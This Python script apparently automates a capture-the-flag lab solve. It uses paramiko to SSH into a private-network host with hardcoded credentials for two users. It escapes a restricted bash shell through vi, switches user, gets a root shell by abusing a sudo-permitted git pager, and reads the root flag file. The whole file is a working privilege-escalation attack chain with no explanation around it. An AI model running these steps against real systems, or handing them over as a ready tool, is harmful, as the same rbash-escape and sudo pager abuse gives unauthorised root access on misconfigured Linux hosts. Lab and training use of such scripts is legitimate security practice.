#!/usr/bin/env python3
import time, select, paramiko

host, port = "10.0.2.8", 7744

def drain(chan, wait=1.0, label=""):
    end = time.time() + wait
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([chan], [], [], 0.2)
        if r:
            try:
                d = chan.recv(65535)
            except Exception:
                break
            if not d:
                break
            buf += d
            end = time.time() + 0.4
    out = buf.decode(errors="replace")
    if label:
        print(f"\n----- {label} -----")
    print(out, end="")
    return out

c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(host, port=port, username="tom", password="parturient",
          timeout=15, allow_agent=False, look_for_keys=False)
chan = c.invoke_shell(width=200, height=50)
drain(chan, 1.5, "login")

# escape rbash via vi, fix PATH
chan.send("vi\n"); time.sleep(1.5); drain(chan, 0.8)
chan.send(":set shell=/bin/bash\n"); time.sleep(0.4)
chan.send(":shell\n"); time.sleep(1.2); drain(chan, 0.8)
chan.send("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"); time.sleep(0.5)

# become jerry
chan.send("su jerry\n"); time.sleep(1.2); drain(chan, 0.8)
chan.send("adipiscing\n"); time.sleep(1.5); drain(chan, 1.0, "jerry shell")

# GTFOBins: sudo git pager -> !/bin/sh
chan.send("sudo -l\n"); time.sleep(1.2); drain(chan, 1.0, "sudo -l")
chan.send("sudo /usr/bin/git -p help config\n"); time.sleep(3.0); drain(chan, 2.0, "git help pager")
chan.send("!/bin/sh\n"); time.sleep(2.0); drain(chan, 2.0, "shell from pager")

chan.send("id; hostname; whoami\n"); time.sleep(1.5); drain(chan, 1.5, "root identity")
chan.send("ls -la /root; echo ---; cat /root/final-flag.txt\n")
time.sleep(2.0); drain(chan, 2.0, "root flag read")
c.close()
